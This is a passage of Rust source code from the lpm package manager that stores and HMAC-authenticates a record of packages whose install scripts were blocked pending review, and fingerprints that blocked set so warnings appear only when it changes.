//! — `<project_dir>/.lpm/build-state.json` persistence layer.
//!
//! This file is the spine of the `lpm approve-scripts` review flow. It captures
//! the install-time blocked set (packages with lifecycle scripts that aren't
//! covered by an existing strict approval) so:
//!
//! 1. The post-install warning ("8 packages blocked") only fires when the
//!    blocked set has CHANGED since the last install — repeated installs of
//!    the same project don't re-warn.
//! 2. `lpm approve-scripts` doesn't have to re-walk the store on startup —
//!    it reads from this file directly.
//!
//! ## Location
//!
//! `<project_dir>/.lpm/build-state.json` (NOT `node_modules/.lpm/build-state.json`).
//! See **F7** in the status doc for the rationale: `.lpm/` next to
//! `package.json` survives `rm -rf node_modules`, matches the existing
//! `install-hash` convention, and avoids colliding with the linker's
//! pnpm-style internal store at `node_modules/.lpm/`.
//!
//! ## Schema versioning
//!
//! [`BUILD_STATE_VERSION`] is bumped on every breaking change. The reader
//! returns `None` for unknown versions (forward-compat: never read state
//! files newer than what we know how to parse).
//!
//! ## Atomic writes
//!
//! [`write_build_state`] uses an exclusively created same-directory staging
//! file and atomic replacement. A crash mid-write leaves the previous state
//! file intact rather than producing a half-written file the reader chokes on.

use hmac::{Hmac, KeyInit, Mac};
use lpm_common::LpmError;
use lpm_security::{SecurityPolicy, TrustMatch, triage::StaticTier};
#[cfg(any(test, feature = "test-support"))]
use lpm_store::PackageStore;
use lpm_workspace::ProvenanceSnapshot;
use rand::TryRng;
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::collections::HashSet;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};

/// Schema version for [`BuildState`].
///
/// **Bump policy:** bump on breaking changes or whenever an authenticated
/// top-level field is added that older readers would drop before verifying the
/// HMAC (which would otherwise surface as a false tampering error on older
/// binaries). Version 2 adds `pending_trusted_packages` alongside v1 fields;
/// readers accept `<= BUILD_STATE_VERSION` (backward-compatible with v1 state)
/// and refuse newer versions with an explicit "written by a newer lpm" error.
pub const BUILD_STATE_VERSION: u32 = 2;

/// Filename inside `<project_dir>/.lpm/`.
pub const BUILD_STATE_FILENAME: &str = "build-state.json";

static BUILD_STATE_WRITE_NS: AtomicU64 = AtomicU64::new(0);
static BUILD_STATE_WRITE_COUNT: AtomicU64 = AtomicU64::new(0);

#[derive(Debug, Clone, Copy, Default)]
pub struct BuildStateWriteTiming {
    pub write_ms: u64,
    pub write_count: u64,
}

pub fn reset_write_timing() {
    BUILD_STATE_WRITE_NS.store(0, Ordering::Relaxed);
    BUILD_STATE_WRITE_COUNT.store(0, Ordering::Relaxed);
}

pub fn snapshot_write_timing() -> BuildStateWriteTiming {
    BuildStateWriteTiming {
        write_ms: BUILD_STATE_WRITE_NS.load(Ordering::Relaxed) / 1_000_000,
        write_count: BUILD_STATE_WRITE_COUNT.load(Ordering::Relaxed),
    }
}

fn record_write_timing(elapsed: std::time::Duration) {
    BUILD_STATE_WRITE_NS.fetch_add(elapsed.as_nanos() as u64, Ordering::Relaxed);
    BUILD_STATE_WRITE_COUNT.fetch_add(1, Ordering::Relaxed);
}

/// Top-level shape of `build-state.json`.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct BuildState {
    /// Bumped on every breaking change to this struct or to
    /// [`BlockedPackage`]. Readers compare against [`BUILD_STATE_VERSION`]
    /// and treat any mismatch as "no state, re-emit warning".
    pub state_version: u32,
    /// Deterministic SHA-256 over the sorted blocked-package list.
    /// Used by the install pipeline to decide whether to suppress the
    /// "N packages blocked" banner — it suppresses iff the fingerprint
    /// matches the previous run.
    pub blocked_set_fingerprint: String,
    /// RFC 3339 timestamp of when this state file was written. Used by
    /// future stale-state detection but not by  the     /// suppression logic, which is purely fingerprint-based.
    pub captured_at: String,
    /// The packages whose lifecycle scripts were blocked at the time of
    /// the install that wrote this file. Sorted by `(name, version)` for
    /// deterministic fingerprinting.
    pub blocked_packages: Vec<BlockedPackage>,

    /// HMAC over every other serialized field, keyed by machine-local state
    /// outside the project. Approval flows require it before trusting any
    /// captured tier or artifact metadata.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub authentication_tag: Option<String>,

    /// M3: audit trail for `--ignore-provenance-drift[-all]`. Set to
    /// `Some(...)` when the install that wrote this state file had a
    /// drift override active. `None` means drift was enforced normally.
    /// Skipped from on-disk JSON when None to keep the common-case
    /// shape clean and forward-compatible with pre-fix readers.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub drift_ignore_override: Option<DriftIgnoreAuditRecord>,

    /// Scripted packages that already match the project's trust policy but
    /// whose lifecycle scripts were skipped by the install that wrote this
    /// state file (for example, a default-deny install without `--auto-build`).
    /// Cleared once an auto-build pass executes them.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub pending_trusted_packages: Vec<PendingTrustedPackage>,
}

/// One trusted scripted package whose lifecycle scripts have not yet executed.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq, PartialOrd, Ord)]
pub struct PendingTrustedPackage {
    pub name: String,
    pub version: String,
}

/// Persistent record of a `--ignore-provenance-drift[-all]` override
/// honoured by the install that wrote `build-state.json`. Surfaces in
/// `lpm doctor` and audit logs so a waiver can't hide indefinitely
/// behind the per-install advisory printed at install time.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct DriftIgnoreAuditRecord {
    /// `"all"` (from `--ignore-provenance-drift-all`) or `"names"`
    /// (from one or more `--ignore-provenance-drift <name>` flags).
    pub mode: String,
    /// Sorted list of package names waived. Empty for `mode = "all"`.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub names: Vec<String>,
    /// RFC 3339 timestamp of when the override was honoured.
    pub honoured_at: String,
}

/// One entry in [`BuildState::blocked_packages`].
///
/// adds the `static_tier`, `provenance_at_capture`,
/// `published_at`, and `behavioral_tags_hash` fields as
/// `Option<T>` with `skip_serializing_if = "Option::is_none"`. This
/// extension is backward-compatible with v1-written state (defaults to
/// `None`). See [`BUILD_STATE_VERSION`] for reader version handling.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct BlockedPackage {
    pub name: String,
    pub version: String,
    /// SRI integrity hash from the lockfile, if known. binds
    /// approvals to this so a registry-side tarball swap re-opens review.
    pub integrity: Option<String>,
    /// Deterministic install-script hash from
    /// `lpm_security::script_hash::compute_script_hash`. binds
    /// approvals to this so any change to the executed script bytes
    /// re-opens review. May be `None` for packages whose store directory
    /// is missing or unreadable at install time (the gate fails closed —
    /// such packages stay blocked until the next install repopulates).
    pub script_hash: Option<String>,
    /// Which install phases (subset of [`lpm_security::EXECUTED_INSTALL_PHASES`])
    /// have non-empty bodies. Used by `lpm approve-scripts` for human display.
    pub phases_present: Vec<String>,
    /// True if there IS an existing rich entry in `trustedDependencies`
    /// for this `name@version` but the stored binding doesn't match the
    /// current `(integrity, script_hash)`. Distinguishes "first-time
    /// blocked" from "previously approved, now drifted, needs re-review".
    pub binding_drift: bool,

    // ─── additions (all optional; see struct doc) ─────────
    /// Static-gate classification from Layer 1 (P2). `None`
    /// in-only state (the field exists but the classifier is not
    /// wired yet) and for packages captured with `script-policy =
    /// "deny" | "allow"` where classification is not applied.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub static_tier: Option<StaticTier>,
    /// What the package's install-time code and manifest reach beyond
    /// the package (see [`lpm_security::reach`]). `None` for rows
    /// captured before the scan existed; bulk approval treats those as
    /// unanalyzed and refuses them.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub reach: Option<lpm_security::reach::ScriptReach>,
    /// Publisher-identity snapshot at capture time. Populated by
    /// (provenance drift). `None` in/P2/P3 state, and for packages
    /// whose registry response contains no attestation bundle.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub provenance_at_capture: Option<ProvenanceSnapshot>,
    /// RFC 3339 publish timestamp as returned by the registry's
    /// metadata `time` map for this version. Populated by from the
    /// TTL-cached metadata the install pipeline already fetches for
    /// the cooldown check. `None` for offline installs or packages
    /// whose metadata response omitted the timestamp.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub published_at: Option<String>,
    /// SHA-256 of the sorted set of behavioral tags that were `true`
    /// on this version's server-computed analysis. Populated by
    /// from the metadata the install pipeline already parses. Used by
    ///'s version-diff UI to surface "behavioral tags changed since
    /// last approval" without re-fetching metadata. `None` for
    /// packages without server-side behavioral analysis.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub behavioral_tags_hash: Option<String>,
    /// Sorted canonical names of the active behavioral
    /// tags whose hash is in `behavioral_tags_hash`. Persisted alongside
    /// the hash so's version-diff UI can render the *delta* (e.g.
    /// `gained network, eval`), not just "tags changed". The hash is
    /// kept for fast equality / fingerprinting; the names enable
    /// human-readable rendering without a re-fetch.
    ///
    /// Populated from the same registry response as
    /// `behavioral_tags_hash` via `lpm_security::triage::active_tag_names`.
    /// `None` whenever `behavioral_tags_hash` is `None`; `Some(vec![])`
    /// when the version has the analysis but every tag is false.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub behavioral_tags: Option<Vec<String>>,
}

/// Result of `capture_blocked_set_after_install` — exposes the new state
/// AND whether the install pipeline should emit the post-install warning.
#[derive(Debug, Clone)]
pub struct BlockedSetCapture {
    /// The fresh `BuildState` that was just persisted.
    pub state: BuildState,
    /// Fingerprint from the previous install, if a state file existed.
    /// `None` means "no previous state" (first install, or state was
    /// deleted, or version mismatch).
    pub previous_fingerprint: Option<String>,
    /// Whether the install pipeline should emit a banner. The rule:
    /// - First install ever (no previous state): true if blocked_packages non-empty
    /// - Fingerprint changed (anything different): true
    /// - All previously blocked are now approved (current empty, prev non-empty): true (positive banner)
    /// - Fingerprint unchanged: false
    /// - First install ever AND no blocked packages: false
    pub should_emit_warning: bool,
    /// True iff the warning is the "all approved!" celebration. Lets the
    /// caller render a different message than the default "N blocked".
    pub all_clear_banner: bool,
}

/// Read the build-state file from `<project_dir>/.lpm/build-state.json`.
///
/// Returns `None` if:
/// - The file is missing
/// - The file fails to parse as JSON
/// - The file's `state_version` is **newer** than this binary supports
///
/// Older `state_version` values (such as v1) are accepted: newly added
/// optional/defaulted fields deserialize to their defaults, producing a valid
/// [`BuildState`] that callers can upgrade on the next install. Newer versions
/// (`> BUILD_STATE_VERSION`) are rejected cleanly instead of failing HMAC
/// verification after dropping unknown fields.
///
/// All three failure modes are treated identically by callers: "no
/// previous state". The caller will write a fresh state on the next
/// install.
pub fn read_build_state(project_dir: &Path) -> Option<BuildState> {
    let path = build_state_path(project_dir);
    let bytes = lpm_common::read_capped_state_file(&path, lpm_common::STATE_FILE_SIZE_CAP_BYTES)
        .ok()
        .flatten()?;
    let state: BuildState = serde_json::from_slice(&bytes).ok()?;
    if state.state_version > BUILD_STATE_VERSION {
        // Newer file written by a future LPM binary. We can't safely
        // interpret its semantics, so treat as missing and let the
        // current run write a fresh state. (Next time the newer LPM
        // runs, it will overwrite with a newer-version file again.)
        tracing::debug!(
            "build-state.json is newer than this binary supports \
             (got v{}, max v{}) — treating as missing",
            state.state_version,
            BUILD_STATE_VERSION,
        );
        return None;
    }
    if state.authentication_tag.is_some() && !verify_build_state_authentication(&state).ok()? {
        tracing::warn!(
            path = %path.display(),
            "build-state authentication failed; treating state as missing"
        );
        return None;
    }
    Some(state)
}

/// Read build state for an approval decision. Unlike the compatibility reader,
/// this refuses unsigned legacy state and surfaces authentication failures.
pub fn read_build_state_for_approval(project_dir: &Path) -> Result<Option<BuildState>, LpmError> {
    let path = build_state_path(project_dir);
    let Some(bytes) =
        lpm_common::read_capped_state_file(&path, lpm_common::STATE_FILE_SIZE_CAP_BYTES)?
    else {
        return Ok(None);
    };
    let state: BuildState = serde_json::from_slice(&bytes).map_err(|error| {
        LpmError::SecurityApprovalStore(format!(
            "{} is malformed and cannot authorize script approvals: {error}",
            path.display(),
        ))
    })?;
    if state.state_version > BUILD_STATE_VERSION {
        return Err(LpmError::SecurityApprovalStore(format!(
            "{} was written by a newer lpm; reinstall before approving scripts",
            path.display(),
        )));
    }
    if state.authentication_tag.is_none() {
        return Err(LpmError::SecurityApprovalStore(format!(
            "{} is unsigned legacy state; run `lpm install` to recapture it before approving scripts",
            path.display(),
        )));
    }
    if !verify_build_state_authentication(&state)? {
        return Err(LpmError::SecurityApprovalStore(format!(
            "{} failed authentication; possible tampering. Run `lpm install` to recapture the blocked set",
            path.display(),
        )));
    }
    let expected_fingerprint = compute_blocked_set_fingerprint(&state.blocked_packages);
    if state.blocked_set_fingerprint != expected_fingerprint {
        return Err(LpmError::SecurityApprovalStore(format!(
            "{} has an invalid blocked-set fingerprint; run `lpm install` to recapture it",
            path.display(),
        )));
    }
    Ok(Some(state))
}

fn build_state_semantically_equal(existing: &BuildState, candidate: &BuildState) -> bool {
    existing.state_version == candidate.state_version
        && existing.authentication_tag.is_some()
        && existing.blocked_set_fingerprint == candidate.blocked_set_fingerprint
        && existing.blocked_packages == candidate.blocked_packages
        && existing.drift_ignore_override == candidate.drift_ignore_override
        && existing.pending_trusted_packages == candidate.pending_trusted_packages
}

fn write_build_state_if_changed(
    project_dir: &Path,
    state: &BuildState,
    existing: Option<&BuildState>,
) -> Result<(), LpmError> {
    let write_start = std::time::Instant::now();
    let mut authenticated = state.clone();
    authenticated.blocked_set_fingerprint =
        compute_blocked_set_fingerprint(&authenticated.blocked_packages);
    if existing.is_some_and(|prev| build_state_semantically_equal(prev, &authenticated)) {
        return Ok(());
    }

    lpm_common::ensure_project_state_dir(project_dir)?;

    let target = build_state_path(project_dir);
    authenticated.authentication_tag = None;
    authenticated.authentication_tag = Some(sign_build_state(&authenticated)?);
    let json = serde_json::to_string_pretty(&authenticated)
        .map_err(|e| LpmError::Internal(format!("failed to serialize build state: {e}")))?;
    lpm_common::write_file_atomic(&target, format!("{json}\n")).map_err(|e| {
        LpmError::Io(std::io::Error::new(
            e.kind(),
            format!(
                "failed to atomically write build state: {e} (target: {})",
                target.display()
            ),
        ))
    })?;
    record_write_timing(write_start.elapsed());
    Ok(())
}

/// Atomically write `state` to `<project_dir>/.lpm/build-state.json`, skipping
/// the write when the existing authenticated file is semantically unchanged.
///
/// A crash before replacement leaves the previous state file intact rather
/// than corrupting it.
pub fn write_build_state(project_dir: &Path, state: &BuildState) -> Result<(), LpmError> {
    let existing = read_build_state(project_dir);
    write_build_state_if_changed(project_dir, state, existing.as_ref())
}

/// Write an empty authenticated v2 [`BuildState`] (zero blocked and zero
/// pending trusted packages) for zero-dependency installs so commands like
/// `lpm approve-scripts --list` see a clean empty state rather than `not_found`
/// and stale v1 state files converge cleanly to v2.
pub fn write_empty_build_state(project_dir: &Path) -> Result<(), LpmError> {
    let state = BuildState {
        state_version: BUILD_STATE_VERSION,
        blocked_set_fingerprint: compute_blocked_set_fingerprint(&[]),
        captured_at: current_rfc3339(),
        blocked_packages: Vec::new(),
        authentication_tag: None,
        drift_ignore_override: None,
        pending_trusted_packages: Vec::new(),
    };
    write_build_state(project_dir, &state)
}

type BuildStateHmac = Hmac<Sha256>;
const BUILD_STATE_SECRET_BYTES: usize = 32;

fn build_state_payload(state: &BuildState) -> Result<Vec<u8>, LpmError> {
    let mut payload = state.clone();
    payload.authentication_tag = None;
    serde_json::to_vec(&payload).map_err(LpmError::from)
}

fn sign_build_state(state: &BuildState) -> Result<String, LpmError> {
    let secret = get_or_create_build_state_secret()?;
    let mut mac = BuildStateHmac::new_from_slice(&secret)
        .map_err(|error| LpmError::Internal(format!("build-state signer init failed: {error}")))?;
    mac.update(&build_state_payload(state)?);
    Ok(hex::encode(mac.finalize().into_bytes()))
}

fn verify_build_state_authentication(state: &BuildState) -> Result<bool, LpmError> {
    let Some(tag) = state.authentication_tag.as_deref() else {
        return Ok(false);
    };
    let expected = match hex::decode(tag) {
        Ok(expected) => expected,
        Err(_) => return Ok(false),
    };
    let Some(secret) = read_build_state_secret()? else {
        return Err(LpmError::SecurityApprovalStore(
            "build-state signing secret is missing; reinstall before approving scripts".into(),
        ));
    };
    let mut mac = BuildStateHmac::new_from_slice(&secret)
        .map_err(|error| LpmError::Internal(format!("build-state signer init failed: {error}")))?;
    mac.update(&build_state_payload(state)?);
    Ok(mac.verify_slice(&expected).is_ok())
}

/// Creates the build-state signing secret in the background when this LPM
/// home has none, so its fsyncs overlap the install instead of delaying the
/// build-state write. Signing waits on the secret's lock for a creation still
/// in flight, and dropping the guard waits for it to end.
pub struct SigningSecretPreparation(Option<std::thread::JoinHandle<()>>);

impl SigningSecretPreparation {
    pub fn start() -> Self {
        use std::sync::{Mutex, OnceLock};
        static PREP_IN_FLIGHT: OnceLock<Mutex<HashSet<PathBuf>>> = OnceLock::new();

        if crate::test_overrides_enabled() {
            return Self(None);
        }
        // Resolve the target secret path synchronously on the calling thread
        // so background creation stays bound to the caller's `LPM_HOME` and
        // deduplication is scoped per secret path rather than process-wide.
        let Ok(secret_path) = build_state_secret_path() else {
            return Self(None);
        };
        if !matches!(
            secret_path.symlink_metadata(),
            Err(error) if error.kind() == std::io::ErrorKind::NotFound
        ) {
            return Self(None);
        }
        let in_flight = PREP_IN_FLIGHT.get_or_init(|| Mutex::new(HashSet::new()));
        {
            let mut active = in_flight
                .lock()
                .unwrap_or_else(std::sync::PoisonError::into_inner);
            if !active.insert(secret_path.clone()) {
                return Self(None);
            }
        }
        let thread_path = secret_path.clone();
        let creation = std::thread::Builder::new()
            .name("lpm-build-state-secret".into())
            .spawn(move || {
                struct ResetEntry {
                    path: PathBuf,
                }
                impl Drop for ResetEntry {
                    fn drop(&mut self) {
                        if let Some(in_flight) = PREP_IN_FLIGHT.get() {
                            in_flight
                                .lock()
                                .unwrap_or_else(std::sync::PoisonError::into_inner)
                                .remove(&self.path);
                        }
                    }
                }
                let _reset = ResetEntry {
                    path: thread_path.clone(),
                };
                // Signing retries the creation and reports its error.
                let _ = get_or_create_build_state_secret_at(&thread_path, || {});
            });
        match creation {
            Ok(handle) => Self(Some(handle)),
            Err(_) => {
                in_flight
                    .lock()
                    .unwrap_or_else(std::sync::PoisonError::into_inner)
                    .remove(&secret_path);
                Self(None)
            }
        }
    }
}

impl Drop for SigningSecretPreparation {
    fn drop(&mut self) {
        if let Some(creation) = self.0.take() {
            let _ = creation.join();
        }
    }
}

fn build_state_secret_path() -> Result<PathBuf, LpmError> {
    Ok(lpm_common::LpmRoot::from_env()?
        .root()
        .join("security")
        .join("build-state-secret.hex"))
}

fn read_build_state_secret() -> Result<Option<Vec<u8>>, LpmError> {
    if crate::test_overrides_enabled() {
        return Ok(Some(vec![0x5a; BUILD_STATE_SECRET_BYTES]));
    }
    let path = build_state_secret_path()?;
    read_build_state_secret_at(&path)
}

/// The signing secret at `path`, kept to its owner first, as one an earlier
/// release wrote may not be.
fn read_build_state_secret_at(path: &Path) -> Result<Option<Vec<u8>>, LpmError> {
    let unreadable = |error: &dyn std::fmt::Display| {
        LpmError::SecurityApprovalStore(format!(
            "failed to read build-state signing secret {}: {error}",
            path.display(),
        ))
    };
    let file = match lpm_common::atomic_write::open_owner_only_file(path, false) {
        Ok(file) => file,
        Err(error) if error.kind() == std::io::ErrorKind::NotFound => return Ok(None),
        Err(error) => return Err(unreadable(&error)),
    };
    let (raw, _) = lpm_common::read_text_file_capped_from_open_file(file, path, 256)
        .map_err(|error| unreadable(&error))?;
    let secret = hex::decode(raw.trim()).map_err(|error| {
        LpmError::SecurityApprovalStore(format!(
            "build-state signing secret {} is corrupt: {error}",
            path.display(),
        ))
    })?;
    if secret.len() != BUILD_STATE_SECRET_BYTES {
        return Err(LpmError::SecurityApprovalStore(format!(
            "build-state signing secret {} has the wrong length",
            path.display(),
        )));
    }
    Ok(Some(secret))
}

fn get_or_create_build_state_secret() -> Result<Vec<u8>, LpmError> {
    if crate::test_overrides_enabled() {
        return Ok(vec![0x5a; BUILD_STATE_SECRET_BYTES]);
    }
    let path = build_state_secret_path()?;
    get_or_create_build_state_secret_at(&path, || {})
}

fn get_or_create_build_state_secret_at(
    path: &Path,
    after_staging_file_create: impl FnOnce(),
) -> Result<Vec<u8>, LpmError> {
    if let Some(secret) = read_build_state_secret_at(path)? {
        return Ok(secret);
    }
    if let Some(parent) = path.parent() {
        lpm_common::ensure_owner_only_state_dir_from_env(parent)?;
    }
    let lock_path = path.with_extension("lock");
    let _lock = lpm_common::acquire_single_file_exclusive_lock_from_file(
        lpm_common::atomic_write::open_owner_only_file(&lock_path, true)?,
    )?;
    if let Some(secret) = read_build_state_secret_at(path)? {
        return Ok(secret);
    }

    let mut secret = [0_u8; BUILD_STATE_SECRET_BYTES];
    rand::rngs::SysRng
        .try_fill_bytes(&mut secret)
        .map_err(|error| {
            LpmError::SecurityApprovalStore(format!(
                "failed to generate build-state signing secret: {error}"
            ))
        })?;
    lpm_common::write_file_atomic_with(
        path,
        lpm_common::AtomicWriteOptions::new()
            .owner_only()
            .sync_file()
            .sync_parent(),
        |file| -> Result<(), LpmError> {
            use std::io::Write;
            after_staging_file_create();
            writeln!(file, "{}", hex::encode(secret))?;
            Ok(())
        },
    )?;
    Ok(secret.to_vec())
}

/// Compute the deterministic fingerprint over a slice of blocked packages.
///
/// **Determinism contract:** the fingerprint MUST be stable across:
/// - Reorders of the input slice (sorted internally before hashing)
/// - Different operating systems
/// - Different versions of `serde_json` (we don't serialize through it)
///
/// The hash input format is one line per package, NUL-terminated:
///   `<name>@<version>|<integrity-or-empty>|<script_hash-or-empty>|<tier>\x00`
/// sorted by `(name, version)` ascending. The output is `sha256-<hex>`
/// to match the script_hash format.
pub fn compute_blocked_set_fingerprint(packages: &[BlockedPackage]) -> String {
    let mut keys: Vec<String> = packages
        .iter()
        .map(|p| {
            format!(
                "{}@{}|{}|{}|{}",
                p.name,
                p.version,
                p.integrity.as_deref().unwrap_or(""),
                p.script_hash.as_deref().unwrap_or(""),
                match p.static_tier {
                    Some(StaticTier::Green) => "green",
                    Some(StaticTier::Amber) => "amber",
                    Some(StaticTier::AmberLlm) => "amber-llm",
                    Some(StaticTier::Red) => "red",
                    None => "unclassified",
                },
            )
        })
        .collect();
    keys.sort();

    let mut hasher = Sha256::new();
    for key in keys {
        hasher.update(key.as_bytes());
        hasher.update([0u8]);
    }
    format!("sha256-{}", hex_lower(&hasher.finalize()))
}

/// Per-package metadata  that enriches the captured
/// blocked-set beyond what's derivable from the store alone.
///
/// The install pipeline already fetches registry metadata during the
/// cooldown check for every resolved package; extends that
/// fetch to also forward `publishedAt` and a hash of the package's
/// server-computed behavioral tags into `BlockedPackage`. Both fields
/// are optional and missing entries degrade gracefully to `None` in
/// the output (offline installs, npm packages without server-side
/// behavioral analysis, lockfile fast-path without a metadata fetch
/// for that version — all work).
///
/// Keyed by `(name, version)` rather than a richer package identity
/// because the blocked-set capture operates on the `installed` tuple
/// list, not lockfile rows.
#[derive(Debug, Clone, Default)]
pub struct BlockedSetMetadata {
    pub by_pkg:
        std::collections::HashMap<(String, String, Option<String>), BlockedSetMetadataEntry>,
}

/// One entry in [`BlockedSetMetadata`].
#[derive(Debug, Clone, Default)]
pub struct BlockedSetMetadataEntry {
    /// RFC 3339 publish timestamp from the registry's `time` map for
    /// this version. `None` for offline, fast-path without a metadata
    /// fetch, or packages whose registry response omits the timestamp.
    pub published_at: Option<String>,
    /// SHA-256 over the sorted set of `true` behavioral-analysis tags
    /// (see `lpm_security::triage::hash_behavioral_tag_set`). `None`
    /// for packages without server-side behavioral analysis.
    pub behavioral_tags_hash: Option<String>,
    /// Sorted canonical names of the active behavioral
    /// tags whose hash is `behavioral_tags_hash`. Forwarded into
    /// [`BlockedPackage::behavioral_tags`] so's version-diff UI can
    /// render the *delta* between the prior-approved binding and the
    /// candidate version without a registry re-fetch (which would break
    /// offline updates and add latency). `None` whenever
    /// `behavioral_tags_hash` is `None`.
    pub behavioral_tags: Option<Vec<String>>,
    /// Provenance snapshot captured at
    /// install time from the registry's `dist.attestations` pointer
    /// (via `crate::provenance_fetch::fetch_provenance_snapshot`).
    /// Forwarded into [`BlockedPackage::provenance_at_capture`] by
    /// `compute_blocked_packages_with_metadata` so
    /// `lpm approve-scripts` can propagate it to the binding's
    /// `provenance_at_approval` on approval — closing the
    /// write-path loop.
    ///
    /// `None` for:
    /// - Offline installs (fetcher degraded to `Ok(None)`).
    /// - Packages whose registry omits `dist.attestations` AND the
    ///   install pipeline skipped the per-package fetch (e.g., no
    ///   prior approval reference for this name — no point checking
    ///   drift). The fetcher itself returns
    ///   `Some(ProvenanceSnapshot { present: false, .. })` when the
    ///   registry explicitly has no attestation; that's distinct
    ///   from the install pipeline choosing to skip the fetch
    ///   entirely.
    pub provenance_at_capture: Option<lpm_workspace::ProvenanceSnapshot>,
}

impl BlockedSetMetadata {
    /// Lookup for `(name, version, integrity)`. Returns a reference to the entry
    /// or `None` if the caller didn't provide metadata for this
    /// package (graceful degradation — the captured fields just stay
    /// `None`).
    pub fn get(
        &self,
        name: &str,
        version: &str,
        integrity: Option<&str>,
    ) -> Option<&BlockedSetMetadataEntry> {
        self.by_pkg.get(&(
            name.to_string(),
            version.to_string(),
            integrity.map(str::to_string),
        ))
    }

    /// Insert / overwrite metadata for `(name, version, integrity)`.
    pub fn insert(
        &mut self,
        name: String,
        version: String,
        integrity: Option<String>,
        entry: BlockedSetMetadataEntry,
    ) {
        self.by_pkg.insert((name, version, integrity), entry);
    }
}

/// Compute the install-time blocked set for a project.
///
/// Walks `installed`, looks at each package's lifecycle scripts via the
/// store, and includes any package whose script hash is NOT covered by
/// an existing strict approval in `policy.trusted_dependencies`.
///
/// Returns the list sorted by `(name, version)` so the caller can pass
/// it directly to [`compute_blocked_set_fingerprint`].
///
/// This wrapper calls [`compute_blocked_packages_with_metadata`] with
/// an empty metadata map; the `published_at` and
/// `behavioral_tags_hash` fields on emitted `BlockedPackage` entries
/// stay `None`. The production install path calls
/// `compute_blocked_packages_with_metadata` directly with a populated
/// map; tests keep using this signature.
#[cfg(any(test, feature = "test-support"))]
pub fn compute_blocked_packages(
    store: &PackageStore,
    installed: &[(String, String, Option<String>)],
    policy: &SecurityPolicy,
) -> Vec<BlockedPackage> {
    // Convenience wrapper: empty metadata + baseline capability
    // inputs. Baseline inputs never flip a strict-matched package
    // into the blocked set, so this preserves pre-6c behavior for
    // every caller that doesn't care about capability enforcement
    // (notably the in-file tests).
    compute_blocked_packages_with_metadata(
        store,
        installed,
        policy,
        &BlockedSetMetadata::default(),
        &crate::capability::CapabilitySet::default(),
        &crate::capability::UserBound::default(),
        None,
    )
}

/// metadata-aware variant of [`compute_blocked_packages`].
///
/// Same logic but forwards per-package `published_at` and
/// `behavioral_tags_hash` from `metadata` into each emitted
/// [`BlockedPackage`]. The fingerprint is unaffected (intentionally —
/// it's a stability metric over *blockable* packages, not over their
/// metadata).
#[allow(clippy::too_many_arguments)]
#[cfg(any(test, feature = "test-support"))]
pub fn compute_blocked_packages_with_metadata(
    store: &PackageStore,
    installed: &[(String, String, Option<String>)],
    policy: &SecurityPolicy,
    metadata: &BlockedSetMetadata,
    // The project's
    // capability request + user bound. Used to catch the     // case: a package whose script-hash approval matches strict
    // but whose capability request widens beyond the user's
    // bound without a matching capability-hash approval. Without
    // this check, such packages would sail past install-time
    // capture (TrustMatch::Strict → not blocked), leaving the
    // user no path to resolve the later `CapabilityNotApproved`
    // that `lpm rebuild` / `lpm rebuild` emits when the script
    // finally tries to run.
    //
    // Baseline defaults from the convenience wrapper produce
    // zero behavior change — baseline requests never widen, so
    // the helper below returns false and the strict-match
    // short-circuit applies as before.
    requested_capabilities: &crate::capability::CapabilitySet,
    user_bound: &crate::capability::UserBound,
    // Ephemeral advisor approval set keyed
    // by `(name, version, Option<integrity>)`. Packages whose
    // triple appears here are EXCLUDED from the blocked set so
    // post-install messaging + `lpm approve-scripts` don't report
    // them as still-blocked after the autoBuild path executed
    // their scripts via the AdvisorApprovedThisRun trust path.
    //
    // Caller-side conditional: install passes `Some(view)` only
    // when auto-build will actually execute approved scripts this
    // run; when auto-build is skipped it passes `None` so approved-
    // but-not-run packages remain in the persisted blocked set and
    // stay reachable via `lpm approve-scripts`. See
    // `select_approvals_for_capture` in `crate::commands::install`.
    //
    // Standalone callers (no install context) pass `None` →
    // identical to the pre-slice-1 behavior.
    advisor_approvals: Option<
        &std::collections::HashSet<crate::triage_advisor_session::AdvisorApprovalKey>,
    >,
) -> Vec<BlockedPackage> {
    compute_blocked_packages_with_metadata_and_baseline(
        &test_capture_packages(store, installed, None),
        policy,
        metadata,
        requested_capabilities,
        user_bound,
        BlockedSetCaptureOptions {
            advisor_approvals,
            execution_exclusions: None,
            registry_packages: None,
            scriptless_pkg_dirs: None,
            scriptless_store: None,
            record_unbuilt_trusted: false,
        },
    )
    .expect("valid test package manifests")
}

#[derive(Debug, Clone)]
pub struct BlockedCapturePackage {
    pub instance_id: Option<lpm_common::PackageInstanceId>,
    pub name: String,
    pub version: String,
    pub integrity: Option<String>,
    pub package_dir: PathBuf,
}

#[cfg(any(test, feature = "test-support"))]
fn test_capture_packages(
    store: &PackageStore,
    installed: &[(String, String, Option<String>)],
    baseline_index: Option<&lpm_store::V2BaselineIndex>,
) -> Vec<BlockedCapturePackage> {
    installed
        .iter()
        .map(|(name, version, integrity)| BlockedCapturePackage {
            instance_id: None,
            name: name.clone(),
            version: version.clone(),
            integrity: integrity.clone(),
            package_dir: resolve_blocked_package_dir(store, name, version, baseline_index),
        })
        .collect()
}

pub struct BlockedSetCaptureOptions<'a> {
    pub advisor_approvals:
        Option<&'a std::collections::HashSet<crate::triage_advisor_session::AdvisorApprovalKey>>,
    pub execution_exclusions: Option<&'a HashSet<crate::commands::rebuild::RebuildPackageIdentity>>,
    /// The install's registry packages, by which a dependency that only
    /// declares a green tool's name is told from the tool's publisher.
    pub registry_packages: Option<&'a crate::commands::rebuild::RegistryPackages>,
    /// Materialized package directories verified during this install's store
